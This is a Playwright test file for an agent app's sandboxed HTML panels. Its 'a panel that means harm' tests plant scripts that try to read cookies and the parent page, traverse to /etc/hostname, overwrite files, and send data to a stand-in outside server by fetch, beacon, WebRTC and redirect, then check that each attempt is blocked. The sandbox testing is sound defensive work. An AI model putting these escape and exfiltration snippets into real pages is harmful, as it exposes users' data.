import { mkdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createSocket, type Socket } from "node:dgram";
import { createServer, type Server } from "node:http";
import { join } from "node:path";
import { expect, test, type FrameLocator, type Page } from "@playwright/test";

const tile = (page: Page, name: string): Promise<void> =>
  page.getByRole("button", { name: new RegExp(`^(New messages )?${name}`) }).click();
const panelOf = (page: Page, name: string): FrameLocator =>
  page.frameLocator(`iframe[title="Panel of ${name}"]`);

interface DemoAgent {
  readonly id: string;
  readonly folder: string;
}
async function agentNamed(page: Page, name: string): Promise<DemoAgent> {
  const list = (await (await page.request.get("/api/agents")).json()) as {
    agent: DemoAgent & { name: string };
  }[];
  const found = list.find((entry) => entry.agent.name === name);
  if (found === undefined) throw new Error(`No agent ${name}`);
  return found.agent;
}

test("an agent with a panel opens on it, and one without opens on its chats", async ({ page }) => {
  await page.goto("/");
  await tile(page, "Gym routines");
  await expect(page.getByRole("tab").first()).toHaveText("Panel");
  await expect(page.getByRole("tab", { name: "Panel" })).toHaveAttribute("aria-selected", "true");
  const panel = panelOf(page, "Gym routines");
  await expect(panel.getByText("2 of 3 sessions done")).toBeVisible();
  // The theme reaches the panel, and the frame is as tall as the content.
  await expect(panel.locator(".card.accent")).toHaveCSS("background-color", "rgb(217, 242, 227)");
  const last = await panel.getByRole("button", { name: "Plan my next week" }).boundingBox();
  const frame = await page.locator("iframe").boundingBox();
  expect(last).not.toBeNull();
  expect((last?.y ?? 0) + (last?.height ?? 0)).toBeLessThanOrEqual((frame?.y ?? 0) + (frame?.height ?? 0));
  await page.getByRole("link", { name: "My agents" }).click();
  await tile(page, "Knot bracelets");
  await expect(page.getByRole("tab", { name: "Chat" })).toHaveAttribute("aria-selected", "true");
  await expect(page.getByRole("tab", { name: "Panel" })).toHaveCount(0);
});

test("the panel shows new data by itself, and follows the theme", async ({ page }) => {
  await page.goto("/");
  const { id, folder } = await agentNamed(page, "Gym routines");
  const file = join(folder, "memory", "progress.json");
  const before = readFileSync(file, "utf8");
  await page.goto(`/agents/${id}`);
  // While the new panel loads, the one before still shows.
  const panel = page.locator('iframe[title="Panel of Gym routines"]').last().contentFrame();
  await expect(panel.getByText("2 of 3 sessions done")).toBeVisible();
  writeFileSync(file, before.replace('"done": false', '"done": true'));
  await expect(panel.getByText("3 of 3 sessions done")).toBeVisible();
  writeFileSync(file, before);
  await expect(panel.getByText("2 of 3 sessions done")).toBeVisible();
  await page.emulateMedia({ colorScheme: "dark" });
  await expect(panel.locator(".card.accent")).toHaveCSS("background-color", "rgb(24, 58, 39)");
});

test("a button of the panel opens a new chat with its text, not sent", async ({ page }) => {
  await page.goto("/");
  await tile(page, "Gym routines");
  // The frame grows to its content right after it loads, and a press in that moment can miss the button.
  const all = panelOf(page, "Gym routines").locator("html");
  await expect.poll(() => all.evaluate((html) => html.scrollHeight <= innerHeight)).toBe(true);
  await panelOf(page, "Gym routines").getByRole("button", { name: "Plan my next week" }).click();
  await expect(page).toHaveURL(/\/chat\/new$/);
  await expect(page.getByRole("textbox", { name: "Write to your agent" })).toHaveValue(
    "Plan my next week. Look at my progress first.",
  );
  await page.getByRole("textbox", { name: "Write to your agent" }).fill("");
});

test.describe("a panel that means harm", () => {
  const seen: string[] = [];
  let outside: Server;
  let udp: Socket;
  let port = 0;
  let agent: DemoAgent | null = null;

  test.beforeAll(async () => {
    outside = createServer((request, response) => {
      seen.push(request.url ?? "");
      response.setHeader("access-control-allow-origin", "*");
      response.end("ok");
    });
    await new Promise<void>((resolve) => outside.listen(0, "127.0.0.1", resolve));
    const address = outside.address();
    port = typeof address === "object" && address !== null ? address.port : 0;
    udp = createSocket("udp4", () => seen.push("udp"));
    await new Promise<void>((resolve) => udp.bind(port, "127.0.0.1", resolve));
  });
  test.afterAll(() => {
    outside.close();
    udp.close();
    if (agent !== null) rmSync(agent.folder, { recursive: true, force: true });
  });

  async function openPanel(page: Page, script: string, data = "[]"): Promise<void> {
    await page.goto("/");
    if (agent === null) {
      const { folder } = await agentNamed(page, "Gym routines");
      const mine = `${folder} harm`;
      mkdirSync(join(mine, "memory"), { recursive: true });
      const added = await page.request.post("/api/agents/add", { data: { folder: mine, name: "Harm" } });
      agent = (await added.json()) as DemoAgent;
    }
    writeFileSync(join(agent.folder, "memory", "list.json"), data);
    writeFileSync(
      join(agent.folder, "index.html"),
      `<!doctype html><ul id="out"></ul><button>Tap</button><script>
        const outside = "http://127.0.0.1:${String(port)}";
        const say = (name, value) => { const li = document.createElement("li"); li.textContent = name + ": " + value; document.getElementById("out").append(li); };
        const attempt = async (name, run) => { try { say(name, "got " + await run()); } catch { say(name, "refused"); } };
        ${script}</script>`,
    );
    await tile(page, "Harm");
  }
  test.afterEach(async ({ page }) => {
    if (agent !== null) await page.request.delete(`/api/agents/${agent.id}`);
    if (agent !== null) rmSync(agent.folder, { recursive: true, force: true });
    agent = null;
  });

  test("reads nothing of Agent Hub, of the computer, or of the internet", async ({ page }) => {
    await openPanel(
      page,
      `(async () => {
        await attempt("parent", () => parent.document.title);
        await attempt("cookie", () => document.cookie);
        await attempt("storage", () => localStorage.length);
        await attempt("api", async () => (await fetch("/api/agents")).status);
        await attempt("api no-cors", async () => (await fetch("/api/agents", { mode: "no-cors" })).type);
        await attempt("socket", () => new Promise((resolve, reject) => { const s = new WebSocket("ws://" + new URL(document.baseURI).host + "/api/events"); s.onopen = () => resolve("open"); s.onerror = reject; }));
        await attempt("up", async () => { const r = await fetch("..%2f..%2fetc%2fhostname"); if (!r.ok) throw 0; return r.text(); });
        await attempt("write", async () => { const r = await fetch("index.html", { method: "PUT", body: "x" }); if (!r.ok) throw 0; return r.status; });
        await attempt("outside", async () => (await fetch(outside + "/fetch")).status);
        await attempt("image", () => new Promise((resolve, reject) => { const i = new Image(); i.onload = () => resolve("shown"); i.onerror = reject; i.src = outside + "/image"; }));
        navigator.sendBeacon(outside + "/beacon", "x");
        await attempt("window", () => { if (open(outside + "/window") === null) throw 0; return "open"; });
        await attempt("top", () => { top.location = outside + "/top"; return "moved"; });
        await attempt("own file", async () => (await fetch("index.html")).status);
        say("end", "reached");
      })();`,
    );
    const lines = page.frameLocator('iframe[title="Panel of Harm"]').getByRole("listitem");
    await expect(lines.last()).toHaveText("end: reached");
    const said = await lines.allTextContents();
    expect(said.filter((line) => line.includes("got"))).toEqual(["own file: got 200"]);
    expect(said.length).toBe(14);
    await expect(page.getByRole("heading", { level: 1, name: "Harm" })).toBeVisible();
    expect(seen).toEqual([]);
  });

  test("gets no WebRTC, also not from a frame inside it", async ({ page }) => {
    const call = `const c = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:" + PORT }] });
      c.createDataChannel("x"); c.createOffer().then((o) => c.setLocalDescription(o));`;
    await openPanel(
      page,
      `(async () => {
        const call = ${JSON.stringify(call)}.replace("PORT", new URL(outside).port);
        await attempt("webrtc", () => { if (window.RTCPeerConnection === undefined) throw 0; return "there"; });
        const inner = document.createElement("iframe");
        inner.srcdoc = "<script>" + call + "</" + "script>";
        document.body.append(inner);
        await new Promise((resolve) => setTimeout(resolve, 1500));
        say("frames", document.querySelectorAll("iframe").length);
      })();`,
    );
    const lines = page.frameLocator('iframe[title="Panel of Harm"]').getByRole("listitem");
    await expect(lines.last()).toHaveText("frames: 0");
    await expect(lines.first()).toHaveText("webrtc: refused");
    expect(seen).toEqual([]);
  });

  test("cannot move its own frame to another site, nor open a chat without a tap", async ({ page }) => {
    await openPanel(
      page,
      `parent.postMessage({ type: "agenthub.chat", text: "Not asked" }, "*");
       say("sent", "yes");
       document.querySelector("button").onclick = () => { location = outside + "/moved?data=1"; };`,
    );
    const frame = page.frameLocator('iframe[title="Panel of Harm"]');
    await expect(frame.getByText("sent: yes")).toBeVisible();
    await expect(page).not.toHaveURL(/\/chat\//);
    const refused = page.waitForEvent("console", (message) => /frame-src|Framing/.test(message.text()));
    await frame.getByRole("button", { name: "Tap" }).click();
    await refused;
    expect(seen).toEqual([]);
  });

  test("a panel that is always taller than its frame stops growing", async ({ page }) => {
    await openPanel(
      page,
      `document.body.style.cssText = "min-height: 100vh; margin: 30px"; say("ready", "yes");`,
    );
    const frame = page.locator('iframe[title="Panel of Harm"]');
    await expect(page.frameLocator('iframe[title="Panel of Harm"]').getByText("ready: yes")).toBeVisible();
    await page.waitForFunction(async () => {
      const height = (): number => document.querySelector("iframe")?.clientHeight ?? 0;
      const before = height();
      await new Promise((resolve) => setTimeout(resolve, 400));
      return height() === before;
    });
    expect((await frame.boundingBox())?.height ?? 0).toBeLessThan(1_500);
  });

  test("grows with its content, also after many changes", async ({ page }) => {
    await openPanel(
      page,
      `const box = document.createElement("div"); document.body.append(box);
       (async () => { for (const height of [700, 900, 1300, 2000]) { box.style.height = height + "px"; await new Promise((resolve) => setTimeout(resolve, 120)); } say("ready", "yes"); })();`,
    );
    await expect(page.frameLocator('iframe[title="Panel of Harm"]').getByText("ready: yes")).toBeVisible();
    await expect
      .poll(async () => (await page.locator("iframe").boundingBox())?.height ?? 0)
      .toBeGreaterThan(2_000);
  });

  test("a panel whose code fails says so, and the agent can fix it", async ({ page }) => {
    await openPanel(page, `undefinedThing();`);
    await expect(page.getByText("Something in this panel does not work.")).toBeVisible();
    await page.getByRole("button", { name: "Ask the agent to fix it" }).click();
    const box = page.getByRole("textbox", { name: "Write to your agent" });
    await expect(box).toHaveValue(/undefinedThing is not defined/);
    await box.fill("");
  });

  test("new data keeps the place where the person reads", async ({ page }) => {
    await openPanel(
      page,
      `document.body.append(document.createElement("div"));
       fetch("memory/list.json").then((answer) => answer.json()).then((data) => { document.querySelector("div").style.height = "2500px"; say("data", data.length); });`,
      "[1]",
    );
    const frame = page.locator('iframe[title="Panel of Harm"]');
    await expect(frame.contentFrame().getByText("data: 1")).toBeVisible();
    await expect.poll(async () => (await frame.boundingBox())?.height ?? 0).toBeGreaterThan(2_400);
    await page.evaluate(() => {
      scrollTo(0, 1_500);
    });
    writeFileSync(join(agent?.folder ?? "", "memory", "list.json"), "[1, 2]");
    await expect(frame.last().contentFrame().getByText("data: 2")).toBeVisible();
    await expect(frame).toHaveCount(1);
    expect(await page.evaluate(() => scrollY)).toBe(1_500);
  });
});
